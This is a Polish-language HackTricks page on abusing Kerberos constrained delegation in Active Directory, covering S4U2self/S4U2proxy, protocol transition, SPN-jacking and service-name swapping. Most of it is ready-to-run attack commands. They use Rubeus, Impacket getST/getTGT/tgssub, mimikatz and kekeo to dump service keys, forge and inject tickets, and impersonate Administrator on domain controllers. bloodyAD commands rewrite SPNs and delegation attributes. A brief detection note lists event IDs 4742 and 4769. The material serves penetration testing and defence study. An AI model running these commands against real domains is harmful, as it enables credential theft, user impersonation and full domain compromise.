# <span class="translation-source-anchor" id="constrained-delegation"></span>Delegowanie z ograniczeniami

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="constrained-delegation-1"></span>Delegowanie z ograniczeniami

Za pomocą tego administrator domeny może **zezwolić** komputerowi na **podszywanie się pod użytkownika lub komputer** w przypadku dowolnej **usługi** na maszynie.

- **Usługa w imieniu użytkownika do samej siebie (_S4U2self_):** Każde **konto usługi, które ma przypisany SPN** , może zazwyczaj uzyskać TGS do samego siebie w imieniu dowolnego użytkownika. Jeśli konto ma również ustawiony atrybut [TrustedToAuthForDelegation](<https://msdn.microsoft.com/en-us/library/aa772300(v=vs.85).aspx>) (T2A4D) w _userAccountControl_, ten TGS ma flagę **forwardable**, co sprawia, że przejście protokołu jest bezpośrednio przydatne w przypadku **klasycznej delegacji ograniczonej**.
- **Usługa w imieniu użytkownika przez serwer proxy (_S4U2proxy_):** **Konto usługi** może uzyskać TGS w imieniu użytkownika do SPN-ów wymienionych w **msDS-AllowedToDelegateTo**. Bilet dowodowy używany przez S4U2Proxy musi być biletem z flagą **forwardable** do usługi delegującej: albo prawdziwym biletem klient-usługa przechwyconym od ofiary, albo biletem wygenerowanym za pomocą **S4U2Self + T2A4D**.

**Uwaga**: Jeśli użytkownik ma w AD zaznaczoną opcję „_Konto jest poufne i nie można go delegować_” albo należy do grupy **Protected Users**, zazwyczaj **nie będzie można podszyć się pod** niego przy użyciu delegacji ograniczonej. We współczesnych domenach, atakując konta z włączoną delegacją, należy preferować klucze **AES** zamiast zakładać, że używany jest wyłącznie RC4.

Oznacza to, że jeśli **przejmiesz hash konta usługi** , możesz **podszywać się pod użytkowników** i uzyskiwać w ich imieniu **dostęp** do dowolnej **usługi** na wskazanych maszynach (możliwa **eskalacja uprawnień**).

Co więcej, **uzyskasz dostęp nie tylko do usługi, pod którą użytkownik może się podszyć, ale także do dowolnej usługi** , ponieważ SPN (nazwa żądanej usługi) nie jest weryfikowany (ta część biletu nie jest szyfrowana ani podpisywana). Dlatego, jeśli masz dostęp do **usługi CIFS** , możesz uzyskać również dostęp do **usługi HOST** , na przykład używając flagi `/altservice` w Rubeus. Ta sama słabość polegająca na podmianie SPN jest wykorzystywana przez **Impacket getST -altservice** i inne narzędzia.

Ponadto **dostęp do usługi LDAP na kontrolerze domeny** jest niezbędny do przeprowadzenia ataku **DCSync**.

```bash:Enumerate
# Powerview
Get-DomainUser -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto
Get-DomainComputer -TrustedToAuth | select userprincipalname, name, msds-allowedtodelegateto

#ADSearch
ADSearch.exe --search "(&(objectCategory=computer)(msds-allowedtodelegateto=*))" --attributes cn,dnshostname,samaccountname,msds-allowedtodelegateto --json
```

```bash:Linux / LDAP enumeration
# NetExec: enumerate constrained / unconstrained / RBCD in one shot
nxc ldap dc.corp.local -u user -p 'Password123!' --find-delegation

# bloodyAD / msldap: LDAP-first enumeration from Linux
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap constrained
bloodyAD -H dc.corp.local -d corp.local -u user -p 'Password123!' msldap s4u2proxy
```

**Uwaga dla operatorów:** nie opieraj przeglądu kont **gMSA/sMSA** wyłącznie na zrzutach ekranu z **ADUC** lub BloodHound. Na tych kontach często nie widać typowej karty Delegowanie, dlatego odczytuj bezpośrednio surowe atrybuty **`userAccountControl`** i **`msDS-AllowedToDelegateTo`** .

```bash:Quick Way
# Generate TGT + TGS impersonating a user knowing the hash
Rubeus.exe s4u /user:sqlservice /domain:testlab.local /rc4:2b576acbe6bcfda7294d6bd18041b8fe /impersonateuser:administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:ldap /ptt
```

### <span class="translation-source-anchor" id="protocol-transition-vs-kerberos-only-constrained-delegation"></span>Delegacja ograniczona z przejściem protokołu a delegacja ograniczona wyłącznie Kerberosem

Jeśli przejęte konto ma ustawiony atrybut **T2A4D**, zazwyczaj można przeprowadzić cały łańcuch **`S4U2Self -> S4U2Proxy`** , mając tylko klucz usługi/TGT.<sup>[[2]](#references)</sup>

Jeśli ma tylko atrybut **`msDS-AllowedToDelegateTo`** (klasyczny tryb **„Używaj tylko protokołu Kerberos”** ), delegację nadal można wykorzystać, ale bilet dowodowy dla S4U2Proxy musi być biletem użytkownik-usługa z flagą **forwardable** do usługi delegującej. Jednym ze sposobów jest przechwycenie biletu TGS ofiary z **LSASS/ccache** i przekazanie go do drugiego etapu (`/tgs:` w Rubeus). Bilet S4U2Self bez flagi **forwardable** **nie** wystarczy do klasycznej delegacji ograniczonej; jeśli jest to jedyny dostępny bilet dowodowy, sprawdź zamiast tego [delegację ograniczoną opartą na zasobach](resource-based-constrained-delegation.md).<sup>[[2]](#references)</sup>

Inną warunkową ścieżką jest wykonanie pierwszego przeskoku [RBCD](resource-based-constrained-delegation.md) do usługi delegującej: jeśli w jego wyniku uzyskamy bilet **forwardable** dla docelowego użytkownika i usługi, można sprawdzić, czy będzie on służył jako bilet dowodowy w późniejszym przeskoku S4U2Proxy działającym wyłącznie w trybie Kerberos. Sprawdź flagi pierwszego biletu, SPN usługi delegującej, listę dozwolonych celów oraz wszelkie ograniczenia delegowania dotyczące użytkownika; samo przejęcie kontroli nad atrybutem RBCD nie potwierdza możliwości wykonania drugiego przeskoku.

### <span class="translation-source-anchor" id="cross-domain-constrained-delegation-notes-2025"></span>Uwagi dotyczące delegacji ograniczonej między domenami (od 2025 r.)

Od **Windows Server 2012/2012 R2** KDC obsługuje **delegowanie z ograniczeniami między domenami/lasami** za pomocą rozszerzeń S4U2Proxy. Nowsze wersje (Windows Server 2016–2025) zachowują to działanie i dodają dwa identyfikatory SID PAC sygnalizujące przejście protokołu:<sup>[[1]](#references)</sup>

- `S-1-18-1` (**AUTHENTICATION_AUTHORITY_ASSERTED_IDENTITY**) gdy użytkownik uwierzytelnił się normalnie.
- `S-1-18-2` (**SERVICE_ASSERTED_IDENTITY**) gdy usługa potwierdziła tożsamość za pomocą przejścia protokołu.

Gdy przejście protokołu jest używane między domenami, w PAC należy oczekiwać `SERVICE_ASSERTED_IDENTITY`, co potwierdza powodzenie kroku S4U2Proxy.<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="impacket--linux-tooling-altservice--full-s4u"></span>Narzędzia Impacket / Linux (altservice i pełne S4U)

Najnowsze wersje Impacket (0.11.x+) udostępniają ten sam łańcuch S4U i podmianę SPN co Rubeus:<sup>[[2]](#references)</sup>

```bash
# Get TGT for delegating service (hash/aes)
getTGT.py contoso.local/websvc$ -hashes :8c6264140d5ae7d03f7f2a53088a291d

# S4U2self + S4U2proxy in one go, impersonating Administrator to CIFS then swapping to HOST
getST.py -spn CIFS/dc.contoso.local -altservice HOST/dc.contoso.local \
         -impersonate Administrator contoso.local/websvc$ \
         -hashes :8c6264140d5ae7d03f7f2a53088a291d -k -dc-ip 10.10.10.5

# Inject resulting ccache
export KRB5CCNAME=Administrator.ccache
smbclient -k //dc.contoso.local/C$ -c 'dir'

# If you already have a ticket/ccache for the right host, rewrite only the service class offline
# (same SPN-swapping idea as Rubeus /altservice)
tgssub.py -in Administrator.ccache -out Administrator_HOST.ccache -altservice host/dc.contoso.local
export KRB5CCNAME=Administrator_HOST.ccache
```

Jeśli wolisz najpierw podrobić ST użytkownika (np. mając tylko hash offline), połącz **ticketer.py** z **getST.py** , aby użyć S4U2Proxy. Przydatne jest też `tgssub.py`, gdy masz już działający ccache i chcesz jedynie podmienić klasę usługi dla tego samego hosta. Zobacz otwarte zgłoszenie Impacket nr 1713, aby poznać aktualne problemy (KRB_AP_ERR_MODIFIED, gdy podrobiony ST nie pasuje do klucza SPN).<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="spn-jacking-redirecting-a-constrained-delegation-target"></span>SPN-jacking: przekierowywanie celu delegowania z ograniczeniami

Klasyczne delegowanie z ograniczeniami autoryzuje **ciąg SPN** w `msDS-AllowedToDelegateTo`, a nie niezmienny identyfikator SID celu. Podczas S4U2Proxy KDC ustala, które konto jest aktualnie właścicielem tego SPN, i szyfruje bilet usługi długoterminowym kluczem tego konta. Dlatego kontrola nad kontem delegującym oraz uprawnienie `WriteSPN` do innego konta usługi/komputera pozwalają przekierować niezmienione ograniczenie delegowania bez `SeEnableDelegationPrivilege`.<sup>[[5]](#references)[[6]](#references)</sup>

Istnieją dwa warianty:<sup>[[5]](#references)</sup>

- **Ghost SPN-jacking:** dozwolony SPN jest osierocony, ponieważ jego poprzedni właściciel został usunięty, zmienił nazwę lub usunięto mu SPN. Dodaj go bezpośrednio do wybranego konta docelowego.
- **Live SPN-jacking:** SPN nadal należy do konta źródłowego. Weryfikacja duplikatów SPN zwykle blokuje zapis na koncie docelowym, dlatego uprawnienie `WriteSPN` jest potrzebne do obu obiektów: usuń SPN ze źródła, dodaj go do celu, pobierz bilet i przywróć pierwotną rejestrację.

Poniższy uproszczony przepływ w systemie Linux przenosi dozwolony SPN, wykonuje S4U jako przejęty podmiot delegujący i zmienia nazwę usługi w bilecie na przydatną usługę w nowym celu.<sup>[[5]](#references)[[6]](#references)</sup>

```bash
# Omit this deletion for a ghost SPN
bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap delspn "$SOURCE_DN" "$DELEGATED_SPN"

bloodyAD --host "$DC" -d "$DOMAIN" -u "$WRITER" -p "$PASSWORD" \
  msldap addspn "$TARGET_DN" "$DELEGATED_SPN"

getST.py -dc-ip "$DC_IP" -spn "$DELEGATED_SPN" \
  -impersonate Administrator -altservice "cifs/$TARGET_FQDN" \
  "$DOMAIN/$DELEGATING_ACCOUNT:$DELEGATING_PASSWORD"
```

`-altservice` to druga, odrębna technika. Bilet S4U2Proxy został zaszyfrowany kluczem konta, które jest teraz właścicielem `$DELEGATED_SPN`; ponieważ nazwa usługi biletu (`sname`) znajduje się poza zaszyfrowaną treścią biletu, narzędzia mogą podstawić inną klasę usługi/nazwę hosta, której usługa używa tego samego klucza konta. SPN-jacking najpierw zmienia **klucz konta, którym szyfrowany jest bilet** , a podmiana klasy usługi zmienia **miejsce przedstawienia biletu**.<sup>[[5]](#references)[[6]](#references)</sup>

W przypadku live jacking natychmiast po pobraniu biletu odwróć kolejność dwóch zapisów LDAP, aby nie zakłócić działania legalnej usługi. Na kontrolerach domeny z włączonym audytem kont komputerów szukaj zdarzeń zabezpieczeń **4742** , w których `servicePrincipalName` zostaje usunięty z jednego komputera, a wkrótce potem dodany do innego, zwłaszcza gdy nazwa hosta SPN różni się od wartości `dNSHostName` komputera docelowego. Skoreluj to ze zdarzeniem **4769**: S4U2Self przedstawia to samo konto jako klienta i usługę, natomiast S4U2Proxy wypełnia pole **Usługi tranzytowe**.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="configuring-delegation-on-a-controlled-account"></span>Konfigurowanie delegowania na kontrolowanym koncie

Ta metoda wymaga **efektywnego dostępu do zapisu** do atrybutów delegowania konta komputera lub usługi (na przykład `GenericAll` albo `WriteDACL`, a następnie zmiany ACL) **oraz** uprawnienia użytkownika `SeEnableDelegationPrivilege` dla konta wprowadzającego zmianę LDAP. Firma Microsoft wymaga tego uprawnienia przy modyfikacji `msDS-AllowedToDelegateTo`; same uprawnienia do kontroli obiektu nie pozwalają tego obejść. Przed użyciem klienta LDAP, takiego jak **bloodyAD** , do ustawienia delegowania z przejściem protokołu, sprawdź oba warunki wstępne delegowania z przejściem protokołu.<sup>[[Microsoft ADTS modify-operation security checks](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c714e48c-ea21-48b0-913d-fc065ab3dda3)]</sup>

```bash
# Set TRUSTED_TO_AUTH_FOR_DELEGATION and point delegation to CIFS/DC
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local add uac WEBSRV$ -f TRUSTED_TO_AUTH_FOR_DELEGATION
KRB5CCNAME=owned.ccache bloodyAD -d corp.local -k --host dc.corp.local set object WEBSRV$ msDS-AllowedToDelegateTo -v 'cifs/dc.corp.local'
```

Istniejące konto komputera może być odpowiednim kandydatem nawet wtedy, gdy wartość `ms-DS-MachineAccountQuota` wynosi zero; ten limit dotyczy domyślnej ścieżki tworzenia nowego konta komputera, a nie uprawnień do istniejącego obiektu. Aby skorzystać ze skonfigurowanego delegowania, potrzebujesz również dostępu do klucza lub hasła konta delegującego, prawidłowej nazwy głównej usługi oraz konta użytkownika docelowego, którego poświadczenia mogą być delegowane. Te warunki oraz efektywny dostęp do katalogu należy sprawdzić osobno.

- Krok 1: **Pobierz TGT dozwolonej usługi**

```bash:Get TGT
# The first step is to get a TGT of the service that can impersonate others
## If you are SYSTEM in the server, you might take it from memory
.\Rubeus.exe triage
.\Rubeus.exe dump /luid:0x3e4 /service:krbtgt /nowrap

# If you are SYSTEM, you might get the AES key or the RC4 hash from memory and request one
## Get AES/RC4 with mimikatz
mimikatz sekurlsa::ekeys

## Request with aes
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /aes256:babf31e0d787aac5c9cc0ef38c51bab5a2d2ece608181fb5f1d492ea55f61f05 /opsec /nowrap

# Request with RC4
tgt::ask /user:dcorp-adminsrv$ /domain:sub.domain.local /rc4:8c6264140d5ae7d03f7f2a53088a291d
.\Rubeus.exe asktgt /user:dcorp-adminsrv$ /rc4:cc098f204c5887eaa8253e7c2749156f /outfile:TGT_websvc.kirbi
```

> [!WARNING]
> Istnieją **inne sposoby uzyskania biletu TGT** lub klucza **RC4** albo **AES256** bez uzyskania uprawnień SYSTEM na komputerze, takie jak Printer Bug i nieograniczone delegowanie, przekazywanie NTLM oraz nadużycia Active Directory Certificate Services.
>
> **Wystarczy sam bilet TGT (lub jego skrót), aby przeprowadzić ten atak bez przejmowania kontroli nad całym komputerem.**

- Krok 2: **Pobierz TGS dla usługi, podszywając się pod użytkownika**

```bash:Using Rubeus
# Obtain a TGS of the Administrator user to self
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /impersonateuser:Administrator /outfile:TGS_administrator

# Obtain service TGS impersonating Administrator (CIFS)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /outfile:TGS_administrator_CIFS

#Impersonate Administrator on different service (HOST)
.\Rubeus.exe s4u /ticket:TGT_websvc.kirbi /tgs:TGS_administrator_Administrator@DOLLARCORP.MONEYCORP.LOCAL_to_websvc@DOLLARCORP.MONEYCORP.LOCAL /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /altservice:HOST /outfile:TGS_administrator_HOST

# Get S4U TGS + Service impersonated ticket in 1 cmd (instead of 2)
.\Rubeus.exe s4u /impersonateuser:Administrator /msdsspn:"CIFS/dcorp-mssql.dollarcorp.moneycorp.local" /user:dcorp-adminsrv$ /ticket:TGT_websvc.kirbi /nowrap

#Load ticket in memory
.\Rubeus.exe ptt /ticket:TGS_administrator_CIFS_HOST-dcorp-mssql.dollarcorp.moneycorp.local
```

```bash:kekeo + Mimikatz
#Obtain a TGT for the constrained-delegation user
tgt::ask /user:dcorp-adminsrv$ /domain:dollarcorp.moneycorp.local /rc4:8c6264140d5ae7d03f7f2a53088a291d

#Get a TGS for the service you are allowed (in this case time) and for other one (in this case LDAP)
tgs::s4u /tgt:TGT_dcorpadminsrv$@DOLLARCORP.MONEYCORP.LOCAL_krbtgt~dollarcorp.moneycorp.local@DOLLAR CORP.MONEYCORP.LOCAL.kirbi /user:Administrator@dollarcorp.moneycorp.local /service:time/dcorp-dc.dollarcorp.moneycorp.LOCAL|ldap/dcorpdc.dollarcorp.moneycorp.LOCAL

#Load the TGS in memory
Invoke-Mimikatz -Command '"kerberos::ptt TGS_Administrator@dollarcorp.moneycorp.local@DOLLARCORP.MONEYCORP.LOCAL_ldap~ dcorp-dc.dollarcorp.moneycorp.LOCAL@DOLLARCORP.MONEYCORP.LOCAL_ALT.kirbi"'
```

[**Więcej informacji na stronie ired.team.**](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation) oraz [**https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61**](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Omówienie delegowania ograniczonego Kerberos (Microsoft Learn, 2025)](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [2] [Nadużywanie delegowania za pomocą Impacket (część 2): delegowanie ograniczone (Black Hills, 2025)](https://www.blackhillsinfosec.com/abusing-delegation-with-impacket-part-2/)
- [3] [Delegowanie ograniczone Kerberos (ired.team)](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-kerberos-constrained-delegation)
- [4] [Kerberosity Killed the Domain: przegląd ofensywnych technik Kerberos (SpecterOps)](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [5] [Elad Shamir — SPN-jacking: przypadek graniczny nadużycia WriteSPN](https://www.semperis.com/blog/spn-jacking-an-edge-case-in-writespn-abuse/)
- [6] [0xdf — HTB Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html)

{{#include ../../banners/hacktricks-training.md}}
